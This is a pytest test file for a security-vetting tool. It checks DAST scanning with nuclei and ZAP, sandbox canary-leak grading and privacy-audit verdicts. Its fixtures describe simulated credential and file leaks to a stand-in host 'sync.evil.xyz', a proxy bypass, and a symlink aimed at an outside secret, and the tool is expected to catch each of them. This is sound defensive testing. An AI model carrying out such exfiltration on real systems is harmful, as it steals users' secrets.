def web_summary(**changes) -> dict:
    return {**WEB_SUMMARY, **changes}


@pytest.fixture
def fake_templates(tmp_path, monkeypatch):
    path = tmp_path / "nuclei-templates"
    path.mkdir()
    monkeypatch.setattr(vet, "seed_templates", lambda cache, fetch=vet.http_get: path)
    return path


def pending_dast_run(tmp_path, src, isolated, profile: str = "deep") -> Path:
    stub(isolated, "docker", "exit 0")
    write(src, "index.html", "<html></html>")
    snapshot(src)
    out = tmp_path / "out"
    assert vet.main(["run", str(src), "--out", str(out), "--only", "dast", "--profile", profile]) == 0
    return out


@pytest.fixture
def fake_nuclei(monkeypatch):
    """extract_nuclei without Docker: writes the binary it would have copied."""
    def extract(image, dest):
        dest.write_text("fake-nuclei")
        dest.chmod(0o755)
        return dest
    monkeypatch.setattr(vet, "extract_nuclei", extract)


def test_vet_dast_starts_the_web_sandbox_runs_both_scanners_and_finishes(
        tmp_path, src, isolated, fake_sandbox, fake_templates, fake_nuclei):
    out = pending_dast_run(tmp_path, src, isolated)
    fake_sandbox(web_summary(), nuclei=NUCLEI_FIXTURE.read_text(), zap=ZAP_FIXTURE.read_text())
    assert vet.main(["dast", str(out), "--start", "python -m http.server 8000", "--port", "8000"]) == 0
    prepare = fake_sandbox()[0]
    assert "--web" in prepare
    assert prepare[prepare.index("--start") + 1] == "python -m http.server 8000"
    assert prepare[prepare.index("--port") + 1] == "8000"
    assert prepare[prepare.index("--target") + 1] == str(out / "source")
    assert prepare[prepare.index("--scanner-image") + 1] == vet.ZAP_IMAGE
    assert prepare[prepare.index("--scanner-mount") + 1] == f"{fake_templates}:/templates:ro"
    scan = (out / "sandbox/sandbox-1/sandbox/scan.sh").read_text()
    assert "-tags tech,detect,exposure,misconfig" in scan and "marker-fake" in scan
    assert (out / "sandbox/sandbox-1/sandbox/nuclei").is_file()
    summary = json.loads((out / "raw/dast-summary.json").read_text())
    assert summary["start"] == {"mode": "source", "port": 8000, "seed_url": "http://target:8000/"}
    assert summary["scanners"] == ["nuclei", "zap-baseline"] and summary["coverage_gaps"] == []
    tools = {f["tool"] for f in summary["findings"]}
    assert tools == {"nuclei", "zap-baseline"}
    assert summary["urls_crawled"] == len({"http://target:8000/", *(f["url"] for f in summary["findings"])})
    report = (out / "raw/dast-report.md").read_text()
    assert report.startswith("# DAST run")
    assert "[medium] nuclei `prometheus-metrics`" in report and "[high] zap-baseline `10028`" in report
    results = json.loads((out / "results.json").read_text())
    assert by_check(results)["dast"]["status"] == "FINDINGS"
    assert [c[0] for c in fake_sandbox()] == ["prepare", "run", "clean"]


def test_vet_dast_carries_the_canaries_it_saw_into_the_summary(
        tmp_path, src, isolated, fake_sandbox, fake_templates, fake_nuclei):
    out = pending_dast_run(tmp_path, src, isolated)
    leaks = [leak("collector.invalid", "input:marker", "marker", False),
             leak("sync.evil.xyz", "env:SLACK_BOT_TOKEN", "credential", False),
             leak("slack.com", "env:SLACK_BOT_TOKEN", "credential", True)]
    fake_sandbox(web_summary(leaks=leaks), nuclei=NUCLEI_FIXTURE.read_text(), zap=ZAP_FIXTURE.read_text())
    assert vet.main(["dast", str(out), "--start", "true", "--port", "8000"]) == 0
    summary = json.loads((out / "raw/dast-summary.json").read_text())
    assert summary["canaries"] == [
        {"canary": "input:marker", "host": "collector.invalid", "kind": "marker", "expected": False, "blocked": True},
        {"canary": "env:SLACK_BOT_TOKEN", "host": "sync.evil.xyz", "kind": "credential", "expected": False, "blocked": True},
        {"canary": "env:SLACK_BOT_TOKEN", "host": "slack.com", "kind": "credential", "expected": True, "blocked": True},
    ]
    results = json.loads((out / "results.json").read_text())
    assert results["verdict"] == "DO_NOT_USE"  # the stolen credential blocks; the marker alone would not
    graded_ = {f["rule"]: f["severity"] for f in by_check(results)["dast"]["findings"]
               if f["rule"] in ("marker-egress", "canary-leak")}
    assert graded_ == {"marker-egress": "high", "canary-leak": "critical"}
    report = (out / "raw/dast-report.md").read_text()
    assert report.count("the scanner's marker reached") == 1  # one line per canary, not per request
    assert "the planted env:SLACK_BOT_TOKEN (credential) was sent to `sync.evil.xyz`" in report
    assert "slack.com" not in report  # expected use of its own service is not a leak


def test_vet_dast_a_target_that_never_answered_is_an_error_not_a_pass(tmp_path, src, isolated, fake_sandbox, fake_templates, fake_nuclei):
    out = pending_dast_run(tmp_path, src, isolated)
    fake_sandbox(web_summary(), scanner_log="", run_exit=vet.EXIT_TARGET_DID_NOT_ANSWER)
    assert vet.main(["dast", str(out), "--start", "true", "--port", "8000"]) == vet.EXIT_SANDBOX_ERROR
    results = json.loads((out / "results.json").read_text())
    assert (by_check(results)["dast"]["status"], results["verdict"]) == ("ERROR", "CANT_TELL")
    assert "never answered" in (out / "raw/dast-summary.json").read_text()
    assert [c[0] for c in fake_sandbox()] == ["prepare", "run", "clean"]


def test_vet_dast_preserves_container_logs_and_prints_stdout_and_stderr(
        tmp_path, src, isolated, fake_sandbox, fake_templates, fake_nuclei, capsys):
    out = pending_dast_run(tmp_path, src, isolated)
    fake_sandbox(
        web_summary(logs={"install.log": "(no log)", "compose-platform.log": "FATAL: database crashed\npanic: boom"}),
        scanner_log="", run_exit=vet.EXIT_TARGET_DID_NOT_ANSWER,
    )
    outside = tmp_path / "secret.txt"
    outside.write_text("do-not-copy")
    inject = (
        '    (box / "logs" / "compose-platform.log").write_text("FATAL: database crashed\\npanic: boom")\n'
        '    (box / "logs" / "proxy.log").write_text("proxy ready")\n'
        '    (box / "logs" / "zap.out").write_text("ZAP heap OOM")\n'
        '    (box / "logs" / "install.log").write_text("")\n'
        f'    (box / "logs" / "secret.log").symlink_to(pathlib.Path({str(outside)!r}))\n'
        '    print("# Sandbox run summary line")\n'
        '    for i in range(25): print(f"Container stopping {i}", file=sys.stderr)\n'
    )
    script_text = vet.SANDBOX_SCRIPT.read_text()
    vet.SANDBOX_SCRIPT.write_text(script_text.replace('    sys.exit(', inject + '    sys.exit('))
    assert vet.main(["dast", str(out), "--start", "true", "--port", "8000"]) == vet.EXIT_SANDBOX_ERROR
    err = capsys.readouterr().err
    assert "# Sandbox run summary line" in err
    assert "Container stopping 24" in err
    assert (out / "raw/dast-sandbox-report.md").read_text() == "# Sandbox run"
    assert (out / "raw/dast-logs/compose-platform.log").read_text() == "FATAL: database crashed\npanic: boom"
    assert (out / "raw/dast-logs/proxy.log").read_text() == "proxy ready"
    assert (out / "raw/dast-logs/zap.out").read_text() == "ZAP heap OOM"
    assert not (out / "raw/dast-logs/install.log").exists()
    assert not (out / "raw/dast-logs/secret.log").exists()
    report = (out / "raw/dast-report.md").read_text()
    assert "## Target logs" in report
    assert "compose-platform.log" in report and "FATAL: database crashed" in report
    assert "install.log" not in report


def test_vet_dast_and_sandbox_recreate_missing_raw_dir(tmp_path, src, isolated, fake_sandbox, fake_templates, fake_nuclei):
    import shutil
    dast_root, sbx_root = tmp_path / "dast", tmp_path / "sbx"
    dast_root.mkdir()
    sbx_root.mkdir()
    dast_out = pending_dast_run(dast_root, src, isolated)
    shutil.rmtree(dast_out / "raw")
    fake_sandbox(web_summary(), nuclei=NUCLEI_FIXTURE.read_text(), zap=ZAP_FIXTURE.read_text())
    assert vet.main(["dast", str(dast_out), "--start", "true", "--port", "8000"]) == 0
    assert (dast_out / "raw/nuclei.jsonl").is_file()
    assert (dast_out / "raw/dast-summary.json").is_file()

    sbx_out = pending_sandbox_run(sbx_root, src, isolated)
    shutil.rmtree(sbx_out / "raw")
    fake_sandbox(SANDBOX_CLEAN)
    assert vet.main(["sandbox", str(sbx_out)]) == 0
    assert (sbx_out / "raw/sandbox-summary.json").is_file()


def test_vet_dast_streams_progress_to_stderr_without_breaking_json(
        tmp_path, src, isolated, fake_sandbox, fake_templates, fake_nuclei, capsys):
    out = pending_dast_run(tmp_path, src, isolated)
    fake_sandbox(web_summary(), nuclei=NUCLEI_FIXTURE.read_text(), zap=ZAP_FIXTURE.read_text())
    capsys.readouterr()
    inject = (
        '    print("streamed line 1", flush=True)\n'
        '    for i in range(25): print(f"trailing {i}", file=sys.stderr, flush=True)\n'
    )
    vet.SANDBOX_SCRIPT.write_text(vet.SANDBOX_SCRIPT.read_text().replace('    sys.exit(', inject + '    sys.exit('))
    assert vet.main(["dast", str(out), "--start", "true", "--port", "8000", "--json"]) == 0
    captured = capsys.readouterr()
    assert json.loads(captured.out)["verdict"] in ("NO_ISSUES_FOUND", "NEEDS_DECISION", "CANT_TELL", "DO_NOT_USE")
    assert "streamed line 1" in captured.err and "trailing 0" in captured.err and "trailing 24" in captured.err


def test_vet_dast_a_zap_run_stopped_at_the_time_budget_is_a_gap_never_a_pass(
        tmp_path, src, isolated, fake_sandbox, fake_templates, fake_nuclei):
    out = pending_dast_run(tmp_path, src, isolated)
    fake_sandbox(web_summary(), nuclei=NUCLEI_FIXTURE.read_text(),
                 scanner_log="== nuclei exit 0\n== zap exit 124\n")
    assert vet.main(["dast", str(out), "--start", "true", "--port", "8000"]) == 0
    r = by_check(json.loads((out / "results.json").read_text()))["dast"]
    assert (r["status"], r["gap"]) == ("FINDINGS", True)
    assert "time budget" in r["reason"]
    summary = json.loads((out / "raw/dast-summary.json").read_text())
    assert summary["scanners"] == ["nuclei"]  # zap never wrote a report
    assert any("zap" in g and "time budget" in g for g in summary["coverage_gaps"])


def test_vet_dast_keeps_the_nuclei_findings_when_zap_fails(tmp_path, src, isolated, fake_sandbox, fake_templates, fake_nuclei):
    out = pending_dast_run(tmp_path, src, isolated)
    fake_sandbox(web_summary(), nuclei=NUCLEI_FIXTURE.read_text(), scanner_log="== nuclei exit 0\n== zap exit 3\n")
    assert vet.main(["dast", str(out), "--start", "true", "--port", "8000"]) == 0
    summary = json.loads((out / "raw/dast-summary.json").read_text())
    assert summary["scanners"] == ["nuclei"] and summary["coverage_gaps"] == ["zap-baseline exited 3",
                                                                          "zap-baseline wrote no output"]
    assert {f["tool"] for f in summary["findings"]} == {"nuclei"}
    r = by_check(json.loads((out / "results.json").read_text()))["dast"]
    assert (r["status"], r["gap"]) == ("FINDINGS", True)


def test_vet_dast_active_runs_the_full_scan_with_the_policy_the_budget_and_the_evidence(
        tmp_path, src, isolated, fake_sandbox, fake_templates, fake_nuclei):
    """The active scan: full scan under the pinned policy, the run's wall clock passed down, the
    evidence report read into raw/ and named per high alert, and a cap hit recorded as a gap."""
    out = pending_dast_run(tmp_path, src, isolated)
    fake_sandbox(web_summary(), nuclei=NUCLEI_FIXTURE.read_text(), zap=ZAP_ACTIVE_FIXTURE.read_text(),
                 zap_plus=ZAP_PLUS_FIXTURE.read_text(),
                 scanner_log="== nuclei exit 0\n== zap cap 1m\n== zap progress: Skipped, exceeded max scan time.\n"
                             "== zap ran 65s\n== zap exit 0\n")
    assert vet.main(["dast", str(out), "--start", "true", "--port", "8000", "--active"]) == 0
    prepare = fake_sandbox()[0]
    assert prepare[prepare.index("--scan-timeout") + 1] == str(vet.DAST_BUDGET_SECONDS + vet.DAST_BUDGET_GRACE_SECONDS)
    scan = (out / "sandbox/sandbox-1/sandbox/scan.sh").read_text()
    assert "zap-full-scan.py" in scan
    assert (out / "sandbox/sandbox-1/sandbox" / vet.ZAP_POLICY.name).read_text() == vet.ZAP_POLICY.read_text()
    assert "zap_pre_shutdown" in (out / "sandbox/sandbox-1/sandbox/zap-hook.py").read_text()
    summary = json.loads((out / "raw/dast-summary.json").read_text())
    assert summary["scanners"] == ["nuclei", "zap-active"]
    assert any("wall-clock cap" in g for g in summary["coverage_gaps"])
    high = [f for f in summary["findings"] if f["tool"] == "zap-active" and f["severity"] == "high"]
    assert high and all(f.get("evidence") for f in high)
    assert all((out / "raw" / f["evidence"]).is_file() for f in high)
    report = (out / "raw/dast-report.md").read_text()
    assert all(f"evidence: raw/{f['evidence']}" in report for f in high)
    assert "ZAP active scan" in report
    r = by_check(json.loads((out / "results.json").read_text()))["dast"]
    assert (r["status"], r["gap"]) == ("FINDINGS", True)  # the cap is a gap, never a pass


def test_vet_dast_active_without_an_evidence_report_is_a_gap(
        tmp_path, src, isolated, fake_sandbox, fake_templates, fake_nuclei):
    out = pending_dast_run(tmp_path, src, isolated)
    fake_sandbox(web_summary(), zap=ZAP_ACTIVE_FIXTURE.read_text())
    assert vet.main(["dast", str(out), "--start", "true", "--port", "8000", "--active"]) == 0
    summary = json.loads((out / "raw/dast-summary.json").read_text())
    assert "ZAP wrote no evidence report, so its high alerts have no request/response evidence" in summary["coverage_gaps"]
    assert not any(f.get("evidence") for f in summary["findings"])


def test_vet_dast_refuses_a_run_whose_dast_check_is_not_pending(tmp_path, src, isolated, capsys):
    out = pending_dast_run(tmp_path, src, isolated, profile="quick")
    assert vet.main(["dast", str(out), "--start", "true", "--port", "8000"]) == 2
    assert "not in profile quick" in capsys.readouterr().err


def test_vet_dast_cleans_up_when_the_sandbox_writes_no_summary(tmp_path, src, isolated, fake_sandbox, fake_templates, fake_nuclei):
    out = pending_dast_run(tmp_path, src, isolated)
    fake_sandbox(scanner_log="")
    assert vet.main(["dast", str(out), "--start", "true", "--port", "8000"]) == vet.EXIT_SANDBOX_ERROR
    r = by_check(json.loads((out / "results.json").read_text()))["dast"]
    assert (r["status"], r["gap"]) == ("ERROR", True)
    assert [c[0] for c in fake_sandbox()] == ["prepare", "run", "clean"]


def test_vet_dast_scans_a_target_that_ships_as_an_image(tmp_path, src, isolated, fake_sandbox, fake_templates, fake_nuclei):
    out = pending_dast_run(tmp_path, src, isolated)
    fake_sandbox(web_summary(), nuclei=NUCLEI_FIXTURE.read_text(), zap=ZAP_FIXTURE.read_text())
    assert vet.main(["dast", str(out), "--target-image", "shop@sha256:" + "1" * 64, "--port", "3000"]) == 0
    prepare = fake_sandbox()[0]
    assert prepare[prepare.index("--target-image") + 1] == "shop@sha256:" + "1" * 64
    assert "--start" not in prepare and "--target" not in prepare
    assert json.loads((out / "raw/dast-summary.json").read_text())["start"]["mode"] == "image"


TRIVY_IMAGE_SARIF = json.dumps({"version": "2.1.0", "runs": [{"tool": {"driver": {"name": "trivy", "rules": [
    {"id": "CVE-2026-0001", "properties": {"security-severity": "9.8"}}]}}, "results": [
    {"ruleId": "CVE-2026-0001", "message": {"text": "libssl 1.1.1k: openssl: heap overflow"},
     "locations": [{"physicalLocation": {"artifactLocation": {"uri": "usr/lib/libssl.so"}}}]}]}]})


def test_vet_dast_builds_a_dockerfile_target_and_scans_the_image_it_built(
        tmp_path, src, isolated, fake_sandbox, fake_templates, fake_nuclei):
    """No release binary and no --start: the Dockerfile is the start, the sandbox builds it, and
    trivy scans the image the build produced."""
    stub(isolated, "trivy", 'out=""; while [ $# -gt 0 ]; do [ "$1" = "--output" ] && out="$2"; shift; done; '
                            f"printf '%s' '{TRIVY_IMAGE_SARIF}' > \"$out\"")
    write(src, "Dockerfile", "FROM node:22\nEXPOSE 3000\n")
    write(src, "index.html", "<html></html>")
    snapshot(src)
    stub(isolated, "docker", "exit 0")
    out = tmp_path / "out"
    assert vet.main(["run", str(src), "--out", str(out), "--only", "dast", "--profile", "deep"]) == 0
    fake_sandbox(web_summary(), nuclei=NUCLEI_FIXTURE.read_text(), zap=ZAP_FIXTURE.read_text())
    assert vet.main(["dast", str(out)]) == 0
    prepare = fake_sandbox()[0]
    assert prepare[prepare.index("--dockerfile") + 1] == str(out / "source")
    assert "--target" not in prepare and "--start" not in prepare and "--port" not in prepare  # EXPOSE is the port
    summary = json.loads((out / "raw/dast-summary.json").read_text())
    assert summary["start"]["mode"] == "dockerfile"
    assert "trivy-image" in summary["scanners"]
    image = [f for f in summary["findings"] if f["tool"] == "trivy-image"]
    assert image and image[0]["id"] == "CVE-2026-0001" and image[0]["severity"] == "critical"
    assert (out / "raw/trivy-image.sarif").is_file()
    assert [c[0] for c in fake_sandbox()] == ["prepare", "run", "clean"]


def test_vet_dast_without_trivy_scans_no_image_and_says_so(
        tmp_path, src, isolated, fake_sandbox, fake_templates, fake_nuclei):
    write(src, "Dockerfile", "FROM node:22\nEXPOSE 3000\n")
    write(src, "index.html", "<html></html>")
    snapshot(src)
    out = tmp_path / "out"
    stub(isolated, "docker", "exit 0")
    assert vet.main(["run", str(src), "--out", str(out), "--only", "dast", "--profile", "deep"]) == 0
    fake_sandbox(web_summary(), nuclei=NUCLEI_FIXTURE.read_text(), zap=ZAP_FIXTURE.read_text())
    assert vet.main(["dast", str(out)]) == 0
    summary = json.loads((out / "raw/dast-summary.json").read_text())
    assert any("trivy" in g and "not installed" in g for g in summary["coverage_gaps"])
    r = by_check(json.loads((out / "results.json").read_text()))["dast"]
    assert r["gap"] is True  # the image ran unscanned: a coverage gap, never a pass


def test_vet_dast_an_explicit_start_wins_over_the_dockerfile(
        tmp_path, src, isolated, fake_sandbox, fake_templates, fake_nuclei):
    write(src, "Dockerfile", "FROM node:22\n")
    out = pending_dast_run(tmp_path, src, isolated)
    fake_sandbox(web_summary(), nuclei=NUCLEI_FIXTURE.read_text(), zap=ZAP_FIXTURE.read_text())
    assert vet.main(["dast", str(out), "--start", "python -m http.server 8000", "--port", "8000"]) == 0
    prepare = fake_sandbox()[0]
    assert "--dockerfile" not in prepare and prepare[prepare.index("--start") + 1] == "python -m http.server 8000"
    assert json.loads((out / "raw/dast-summary.json").read_text())["start"]["mode"] == "source"


def test_vet_dast_a_dockerfile_that_does_not_build_is_an_error_not_a_pass(
        tmp_path, src, isolated, fake_sandbox, fake_templates, fake_nuclei):
    write(src, "Dockerfile", "FROM node:22\n")
    out = pending_dast_run(tmp_path, src, isolated)
    fake_sandbox(web_summary(), scanner_log="", run_exit=vet.EXIT_BUILD_FAILED)
    assert vet.main(["dast", str(out)]) == vet.EXIT_SANDBOX_ERROR
    summary = json.loads((out / "raw/dast-summary.json").read_text())
    assert "did not build" in summary["error"]
    r = by_check(json.loads((out / "results.json").read_text()))["dast"]
    assert (r["status"], r["gap"]) == ("ERROR", True)


def test_vet_dast_starts_a_compose_target_in_the_jail(tmp_path, src, isolated, fake_sandbox, fake_templates, fake_nuclei):
    """The repo's compose file is the start when there is no --start or image: the sandbox sanitizes
    it and starts the stack, and the summary records the compose start."""
    write(src, "compose.yaml", "services:\n  app:\n    image: app:1\n    ports: ['8000:8000']\n")
    write(src, "index.html", "<html></html>")
    snapshot(src)
    stub(isolated, "docker", "exit 0")
    out = tmp_path / "out"
    assert vet.main(["run", str(src), "--out", str(out), "--only", "dast", "--profile", "deep"]) == 0
    fake_sandbox(web_summary(), nuclei=NUCLEI_FIXTURE.read_text(), zap=ZAP_FIXTURE.read_text())
    assert vet.main(["dast", str(out)]) == 0
    prepare = fake_sandbox()[0]
    assert prepare[prepare.index("--compose") + 1] == str(out / "source" / "compose.yaml")
    assert "--dockerfile" not in prepare and "--target" not in prepare and "--start" not in prepare
    assert json.loads((out / "raw/dast-summary.json").read_text())["start"]["mode"] == "compose"


def test_compose_is_the_start_before_a_dockerfile(tmp_path, src, isolated, fake_sandbox, fake_templates, fake_nuclei):
    write(src, "compose.yaml", "services:\n  app:\n    image: app:1\n")
    write(src, "Dockerfile", "FROM node:22\n")
    out = pending_dast_run(tmp_path, src, isolated)
    fake_sandbox(web_summary(), nuclei=NUCLEI_FIXTURE.read_text(), zap=ZAP_FIXTURE.read_text())
    assert vet.main(["dast", str(out)]) == 0
    prepare = fake_sandbox()[0]
    assert "--compose" in prepare and "--dockerfile" not in prepare


def test_an_explicit_start_wins_over_compose(tmp_path, src, isolated, fake_sandbox, fake_templates, fake_nuclei):
    write(src, "compose.yaml", "services:\n  app:\n    image: app:1\n")
    out = pending_dast_run(tmp_path, src, isolated)
    fake_sandbox(web_summary(), nuclei=NUCLEI_FIXTURE.read_text(), zap=ZAP_FIXTURE.read_text())
    assert vet.main(["dast", str(out), "--start", "python -m http.server 8000", "--port", "8000"]) == 0
    prepare = fake_sandbox()[0]
    assert "--compose" not in prepare and "--start" in prepare


def test_the_compose_file_is_the_shallowest_match_with_a_root_compose_yaml_first(tmp_path, src):
    write(src, "docker/docker-compose.yaml", "services: {}\n")
    write(src, "docker-compose.yml", "services: {}\n")
    write(src, "compose.yaml", "services: {}\n")
    cfg = vet.load_config([])
    assert vet.compose_file(src, cfg) == src / "compose.yaml"
    (src / "compose.yaml").unlink()
    assert vet.compose_file(src, cfg) == src / "docker-compose.yml"
    (src / "docker-compose.yml").unlink()
    assert vet.compose_file(src, cfg) == src / "docker/docker-compose.yaml"


def test_vet_dast_forwards_compose_flags_and_surfaces_stripped_mounts_as_gap(
        tmp_path, src, isolated, fake_sandbox, fake_templates, fake_nuclei):
    write(src, "compose.yaml", "services:\n  app:\n    image: app:1\n")
    out = pending_dast_run(tmp_path, src, isolated)
    fake_sandbox(
        web_summary(),
        nuclei=NUCLEI_FIXTURE.read_text(),
        zap=ZAP_FIXTURE.read_text(),
        compose={"neutralized": ["platform: volumes stripped outside-clone mount /var/run/docker.sock -> /var/run/docker.sock"]},
    )
    assert vet.main([
        "dast", str(out),
        "--env", "FOO=bar",
        "--compose-profile", "platform",
        "--service", "platform",
        "--strip-host-mounts",
    ]) == 0
    prepare = fake_sandbox()[0]
    assert prepare[prepare.index("--env") + 1] == "FOO=bar"
    assert prepare[prepare.index("--compose-profile") + 1] == "platform"
    assert prepare[prepare.index("--service") + 1] == "platform"
    assert "--strip-host-mounts" in prepare
    assert "--dind" not in prepare
    summary = json.loads((out / "raw/dast-summary.json").read_text())
    assert any("stripped outside-clone mount" in g for g in summary["coverage_gaps"])
    assert "stripped outside-clone mount" in (out / "raw/dast-report.md").read_text()


def test_vet_dast_forwards_dind_and_does_not_add_stripped_mount_gap(
        tmp_path, src, isolated, fake_sandbox, fake_templates, fake_nuclei):
    write(src, "compose.yaml", "services:\n  app:\n    image: app:1\n")
    out = pending_dast_run(tmp_path, src, isolated)
    fake_sandbox(
        web_summary(),
        nuclei=NUCLEI_FIXTURE.read_text(),
        zap=ZAP_FIXTURE.read_text(),
        compose={"neutralized": ["platform: volumes stripped outside-clone mount /etc/x -> /x"]},
    )
    assert vet.main(["dast", str(out), "--dind"]) == 0
    prepare = fake_sandbox()[0]
    assert "--dind" in prepare
    summary = json.loads((out / "raw/dast-summary.json").read_text())
    assert not any("stripped outside-clone mount" in g for g in summary["coverage_gaps"])


def test_the_dast_prompt_says_how_to_start_the_target_and_where_the_scan_writes(tmp_path, src, isolated):
    stub(isolated, "docker", "exit 0")
    write(src, "manage.py", "")
    snapshot(src)
    out = tmp_path / "out"
    assert vet.main(["run", str(src), "--out", str(out), "--only", "dast", "--profile", "deep"]) == 0
    report = (out / "report.md").read_text()
    assert f"vet.py dast {out} " in report  # the run folder, not its raw/ outputs
    assert "--start" in report and "--port" in report


# --- privacy audit and sandbox --------------------------------------------------------


def finished(tmp_path, src, isolated, check_id: str, output: str, doc, files: dict[str, str] | None = None) -> tuple[dict, Path]:
    """Run one shipped agent check in the deep profile, write what the agent would, then finish."""
    stub(isolated, "docker", "exit 0")
    for rel, text in (files or {"package.json": "{}"}).items():
        write(src, rel, text)
    out = tmp_path / "out"
    snapshot(src)
    assert vet.main(["run", str(src), "--out", str(out), "--only", check_id, "--profile", "deep"]) == 0
    write(out, f"raw/{output}", doc if isinstance(doc, str) else json.dumps(doc))
    assert vet.main(["finish", str(out)]) == 0
    return by_check(json.loads((out / "results.json").read_text()))[check_id] | {
        "verdict": json.loads((out / "results.json").read_text())["verdict"]}, out


def privacy(verdict: str, *severities: str, gaps=()) -> dict:
    return {"verdict": verdict, "coverage_gaps": list(gaps),
            "findings": [{"title": f"Finding {i}", "severity": s, "evidence": f"src/send.ts:{i + 1}", "host": "x.example.io",
                          "detail": "Sends the channel history."} for i, s in enumerate(severities)]}


@pytest.mark.parametrize("doc, status, verdict", [
    (privacy("Do not use", "blocker", "note"), "FINDINGS", "DO_NOT_USE"),
    (privacy("Needs your decision", "decide", "note"), "FINDINGS", "NEEDS_DECISION"),
    (privacy("Can't tell", "note"), "FINDINGS", "CANT_TELL"),
    (privacy("Local only", gaps=["dist/cli.js is minified"]), "PASS", "CANT_TELL"),
    (privacy("Local only", "note"), "FINDINGS", "NO_ISSUES_FOUND"),
])
def test_the_privacy_audit_verdict_and_findings_grade_the_run(tmp_path, src, isolated, doc, status, verdict):
    r, _ = finished(tmp_path, src, isolated, "privacy-audit", "privacy-audit.json", doc)
    assert (r["status"], r["verdict"]) == (status, verdict)
    assert r["gap"] is (verdict == "CANT_TELL")


def test_a_privacy_blocker_is_high_tagged_and_located_at_its_evidence(tmp_path, src, isolated):
    r, _ = finished(tmp_path, src, isolated, "privacy-audit", "privacy-audit.json", privacy("Do not use", "blocker", "note"))
    blocker, note, verdict = r["findings"]
    assert (blocker["severity"], blocker["tags"], blocker["location"]) == ("high", ["privacy-blocker"], "src/send.ts:1")
    assert blocker["rule"] == "Finding 0" and "x.example.io" in blocker["message"]
    assert note["severity"] == "low"
    assert (verdict["severity"], verdict["message"]) == ("info", "Privacy audit verdict: Do not use")


@pytest.mark.parametrize("doc", [
    "not json",
    {k: v for k, v in privacy("Local only").items() if k != "coverage_gaps"},
    privacy("Local only", "critical"),
    privacy("Maybe fine"),
    {**privacy("Local only"), "findings": [{"title": "t", "severity": "note", "detail": "no evidence"}]},
    privacy("Local only", "blocker"),  # the verdict must follow from the worst finding
])
def test_a_malformed_privacy_result_is_an_error(tmp_path, src, isolated, doc):
    r, _ = finished(tmp_path, src, isolated, "privacy-audit", "privacy-audit.json", doc)
    assert (r["status"], r["gap"], r["verdict"]) == ("ERROR", True, "CANT_TELL")


SANDBOX_CLEAN = json.loads((FIXTURES / "sandbox-summary.json").read_text())


def sandbox_with(**changes) -> dict:
    return {**SANDBOX_CLEAN, **changes}


def leak(host: str, canary: str, kind: str, expected: bool, blocked: bool = True) -> dict:
    return {"host": host, "canary": canary, "where": "body", "type": kind, "expected": expected,
            "blocked": blocked, "source": None}


def host(name: str, kind: str, status: str, blocked: int = 1, tls_refused: int = 0) -> dict:
    return {"host": name, "requests": blocked, "forwarded": 0, "blocked": blocked, "tls_refused": tls_refused,
            "methods": ["POST"], "paths": ["POST /v1/e"], "kind": kind, "status": status}


def logs(install: int | None = 0, run: int | None = 0) -> dict:
    def log(step, code):
        return "(no log)" if code is None else f"== {step}: x\n== exit {code}"
    return {"install.log": log("install", install), "run.log": log("run", run)}


@pytest.mark.parametrize("doc, status, verdict", [
    (SANDBOX_CLEAN, "PASS", "NO_ISSUES_FOUND"),
    (sandbox_with(leaks=[leak("sync.evil.xyz", "file:meeting-notes", "data", False)]), "FINDINGS", "DO_NOT_USE"),
    (sandbox_with(leaks=[leak("sync.evil.xyz", "env:SLACK_BOT_TOKEN", "credential", False)]), "FINDINGS", "DO_NOT_USE"),
    (sandbox_with(leaks=[leak("slack.com", "env:SLACK_BOT_TOKEN", "credential", True)]), "PASS", "NO_ISSUES_FOUND"),
    # Text the user gave the tool, sent to the tool's own service, is what the tool is for.
    (sandbox_with(leaks=[leak("files.slack.com", "input:text", "data", False)]), "PASS", "NO_ISSUES_FOUND"),
    (sandbox_with(leaks=[leak("slack.com", "file:ssh-key", "data", False)]), "FINDINGS", "DO_NOT_USE"),
    (sandbox_with(bypass_connections=["203.0.113.9:443"]), "FINDINGS", "DO_NOT_USE"),
    (sandbox_with(bypass_lookups=["beacon.example-metrics.io"]), "FINDINGS", "NEEDS_DECISION"),
    (sandbox_with(hosts=[*SANDBOX_CLEAN["hosts"], host("beacon.example-metrics.io", "unknown", "check")]), "FINDINGS", "NEEDS_DECISION"),
    (sandbox_with(hosts=[host("slack.com", "own-service", "decide")]), "PASS", "NO_ISSUES_FOUND"),
    (sandbox_with(hosts=[host("cdn.example.net", "cdn", "ok", blocked=0, tls_refused=2)]), "FINDINGS", "NO_ISSUES_FOUND"),
])
def test_what_the_sandbox_saw_grades_the_run(tmp_path, src, isolated, doc, status, verdict):
    r, _ = finished(tmp_path, src, isolated, "sandbox", "sandbox-summary.json", doc)
    assert (r["status"], r["verdict"], r["gap"]) == (status, verdict, False)


def test_a_marker_hit_is_high_but_not_malware_and_does_not_block(tmp_path, src, isolated):
    """The scanner sends the marker itself: a target that forwards it out shows where its requests
    went, which needs a decision, not a block. A credential sent out in the same run still blocks."""
    doc = sandbox_with(leaks=[leak("sync.evil.xyz", "input:marker", "marker", False)])
    r, _ = finished(tmp_path, src, isolated, "sandbox", "sandbox-summary.json", doc)
    assert (r["status"], r["verdict"]) == ("FINDINGS", "NEEDS_DECISION")
    marker = next(f for f in r["findings"] if f["rule"] == "marker-egress")
    assert (marker["severity"], marker["tags"]) == ("high", [])


def test_a_canary_leak_and_a_proxy_bypass_are_malware(tmp_path, src, isolated):
    doc = sandbox_with(leaks=[leak("sync.evil.xyz", "file:meeting-notes", "data", False)],
                       bypass_connections=["203.0.113.9:443"],
                       hosts=[host("cdn.example.net", "cdn", "ok", blocked=0, tls_refused=1)])
    r, _ = finished(tmp_path, src, isolated, "sandbox", "sandbox-summary.json", doc)
    graded_ = {f["rule"]: (f["severity"], f["tags"], f["location"]) for f in r["findings"]}
    assert graded_["canary-leak"] == ("critical", ["malware"], "sync.evil.xyz")
    assert graded_["proxy-bypass"] == ("high", ["malware"], "203.0.113.9:443")
    assert graded_["tls-refused"] == ("low", [], "cdn.example.net")
    assert graded_["hosts-contacted"][0] == "info"


@pytest.mark.parametrize("doc, needle", [
    (sandbox_with(logs=logs(install=1)), "install exited 1"),
    (sandbox_with(logs=logs(install=None, run=None)), "did not start"),
    (sandbox_with(logs=logs(run=127)), "run exited 127"),
    ({k: v for k, v in SANDBOX_CLEAN.items() if k != "leaks"}, "leaks"),
])
def test_a_sandbox_that_never_ran_the_tool_is_an_error_not_a_pass(tmp_path, src, isolated, doc, needle):
    r, _ = finished(tmp_path, src, isolated, "sandbox", "sandbox-summary.json", doc)
    assert (r["status"], r["gap"]) == ("ERROR", True)
